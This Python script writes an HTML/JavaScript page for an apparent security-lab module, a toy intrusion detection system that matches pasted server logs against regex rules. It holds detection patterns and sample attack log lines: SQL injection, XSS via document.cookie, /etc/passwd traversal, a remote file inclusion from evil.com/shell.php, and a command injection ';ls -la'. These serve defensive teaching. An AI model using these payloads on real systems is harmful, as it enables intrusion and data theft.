f = open('/root/ZorvynLab/templates/modules/ids.html', 'w')
f.write("""<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#0a0a0a;color:#00ff41;font-family:'Courier New',monospace;padding:20px}
h2{color:#00ff41;text-shadow:0 0 8px #00ff41;margin-bottom:5px}
.sub{color:#444;font-size:11px;margin-bottom:20px}
.box{background:#0d0d0d;border:1px solid #1a1a1a;padding:20px;border-radius:4px;margin-bottom:15px}
.lbl{font-size:11px;color:#888;display:block;margin-bottom:8px;letter-spacing:1px}
textarea{color:#00ff41;background:#111;border:1px solid #222;padding:10px;width:100%;margin-bottom:12px;font-family:'Courier New',monospace;font-size:12px;border-radius:4px}
.btn{background:transparent;border:1px solid #00ff41;color:#00ff41;padding:10px 25px;font-family:'Courier New',monospace;cursor:pointer;letter-spacing:1px;font-size:13px;margin-right:10px;margin-bottom:8px}
.btn:hover{background:#00ff41;color:#000}
.btn2{border-color:#ffaa00;color:#ffaa00}
.btn2:hover{background:#ffaa00;color:#000}
.btn3{border-color:#555;color:#555}
.output{background:#050505;border:1px solid #1a1a1a;padding:20px;margin-top:15px;white-space:pre-wrap;font-size:13px;line-height:1.8;border-radius:4px}
.stats{display:flex;gap:12px;flex-wrap:wrap;margin-bottom:15px}
.card{background:#0d0d0d;border:1px solid #1a1a1a;padding:12px 18px;flex:1;min-width:100px;text-align:center;border-radius:4px}
.num{font-size:1.8rem;font-weight:bold}
.lbl2{font-size:10px;color:#444;letter-spacing:1px;margin-top:4px}
</style>
</head>
<body>
<h2>>> MODULE 09 // INTRUSION DETECTION SYSTEM</h2>
<p class="sub">// Analyze network logs and detect intrusion patterns in real-time</p>
<div class="stats">
<div class="card"><div class="num" style="color:#00ff41" id="s-total">0</div><div class="lbl2">TOTAL LOGS</div></div>
<div class="card"><div class="num" style="color:#ff4444" id="s-critical">0</div><div class="lbl2">CRITICAL</div></div>
<div class="card"><div class="num" style="color:#ffaa00" id="s-high">0</div><div class="lbl2">HIGH</div></div>
<div class="card"><div class="num" style="color:#00aaff" id="s-medium">0</div><div class="lbl2">MEDIUM</div></div>
<div class="card"><div class="num" style="color:#00ff41" id="s-clean">0</div><div class="lbl2">CLEAN</div></div>
</div>
<div class="box">
<span class="lbl">// PASTE NETWORK / SERVER LOGS</span>
<textarea id="logsInput" rows="7" placeholder="Paste logs here..."></textarea>
<button class="btn" id="btn-run">[ RUN IDS SCAN ]</button>
<button class="btn btn2" id="btn-sample">[ LOAD SAMPLE ATTACK ]</button>
<button class="btn btn3" id="btn-clear">[ CLEAR ]</button>
</div>
<div class="output" id="out">// IDS System ready - paste logs or load sample attack...</div>
<script>
var rules = [
{id:'IDS-001',name:'SQL Injection',sev:'CRITICAL',col:'#ff4444',p:[/union.select/i,/or.1.1/i,/drop.table/i,/insert.into/i,/xp_cmdshell/i,/information_schema/i]},
{id:'IDS-002',name:'XSS Attack',sev:'HIGH',col:'#ff6666',p:[/javascript:/i,/onerror./i,/alert./i,/document.cookie/i,/eval./i]},
{id:'IDS-003',name:'Path Traversal',sev:'CRITICAL',col:'#ff4444',p:[/etc.passwd/i,/etc.shadow/i,/2e%2e/i]},
{id:'IDS-004',name:'Brute Force',sev:'HIGH',col:'#ffaa00',p:[/failed.login/i,/invalid.password/i,/login.attempt/i,/too.many.attempts/i]},
{id:'IDS-005',name:'Scanning Tool',sev:'MEDIUM',col:'#ffaa00',p:[/nmap/i,/masscan/i,/nikto/i,/sqlmap/i,/gobuster/i]},
{id:'IDS-006',name:'Admin Access',sev:'MEDIUM',col:'#ffaa00',p:[/\\/admin/i,/\\/wp-admin/i,/\\/phpmyadmin/i]},
{id:'IDS-007',name:'CMD Injection',sev:'CRITICAL',col:'#ff4444',p:[/;.ls/i,/;.cat/i,/;.rm/i,/whoami/i,/system./i]},
{id:'IDS-008',name:'Bad User Agent',sev:'MEDIUM',col:'#ffaa00',p:[/sqlmap/i,/nikto/i,/nessus/i]},
{id:'IDS-009',name:'File Inclusion',sev:'HIGH',col:'#ff6666',p:[/file=http/i,/file=ftp/i,/php:\\/\\/input/i]},
{id:'IDS-010',name:'Sensitive Files',sev:'HIGH',col:'#ffaa00',p:[/\\.env/i,/config\\.php/i,/\\.htaccess/i,/backup\\.sql/i]}
];

var sampleData = [
"192.168.1.105 - - [21/May/2026] GET /login?user=admin&pass=OR1=1 200",
"10.0.0.22 - - [21/May/2026] GET /search?q=alert(document.cookie) 200",
"185.220.101.5 - - [21/May/2026] GET /etc/passwd 404",
"192.168.1.200 - - [21/May/2026] POST /admin/login 401",
"10.0.0.33 - - [21/May/2026] GET /index.php?page=http://evil.com/shell.php 200",
"192.168.1.105 - - [21/May/2026] Failed login attempt for user admin 401",
"45.33.32.156 - - [21/May/2026] GET /wp-admin 302",
"10.0.0.22 - - [21/May/2026] GET /.env 200",
"192.168.1.1 - - [21/May/2026] GET /home 200",
"192.168.1.105 - - [21/May/2026] GET /search?q=1;ls -la 200"
].join("\\n");

document.getElementById('btn-sample').onclick = function() {
    document.getElementById('logsInput').value = sampleData;
};

document.getElementById('btn-clear').onclick = function() {
    document.getElementById('logsInput').value = '';
    document.getElementById('out').textContent = '// IDS System ready...';
    ['s-total','s-critical','s-high','s-medium','s-clean'].forEach(function(id) {
        document.getElementById(id).textContent = '0';
    });
};

document.getElementById('btn-run').onclick = function() {
    var logs = document.getElementById('logsInput').value.trim();
    var out = document.getElementById('out');
    if (!logs) { out.textContent = '// ERROR: No logs provided'; return; }
    var lines = logs.split('\\n').filter(function(l) { return l.trim(); });
    var crit=0, high=0, med=0, clean=0, res='';
    lines.forEach(function(line, idx) {
        var hits = [];
        rules.forEach(function(r) {
            if (r.p.some(function(p) { return p.test(line); })) hits.push(r);
        });
        if (!hits.length) {
            clean++;
            res += '[' + String(idx+1).padStart(3,'0') + '] CLEAN    : ' + line.substring(0,80) + '\\n';
        } else {
            hits.forEach(function(t) {
                if (t.sev==='CRITICAL') crit++;
                else if (t.sev==='HIGH') high++;
                else med++;
                res += '[' + String(idx+1).padStart(3,'0') + '] [' + t.sev + '] [' + t.id + '] ' + t.name + '\\n';
                res += '      -- ' + line.substring(0,80) + '\\n';
            });
        }
    });
    var total = lines.length;
    var tc = crit + high + med;
    var st = crit>0 ? 'CRITICAL THREATS DETECTED!' : high>0 ? 'HIGH THREATS FOUND' : med>0 ? 'Medium alerts' : 'System Clean';
    document.getElementById('s-total').textContent = total;
    document.getElementById('s-critical').textContent = crit;
    document.getElementById('s-high').textContent = high;
    document.getElementById('s-medium').textContent = med;
    document.getElementById('s-clean').textContent = clean;
    out.innerHTML = '<span style="color:#00aaff">// IDS SCAN REPORT</span>\\n' +
        'Total: ' + total + ' | Threats: ' + tc + ' | Clean: ' + clean + '\\n' +
        'Status: ' + st + '\\n\\n' + res +
        (tc>0 ? '\\n[!] Block attacker IPs\\n[!] Enable WAF\\n[!] Alert security team' : '\\nAll clear. Continue monitoring.');
};
</script>
</body>
</html>""")
f.close()
print("SUCCESS! Lines:", open('/root/ZorvynLab/templates/modules/ids.html').read().count('\\n'))
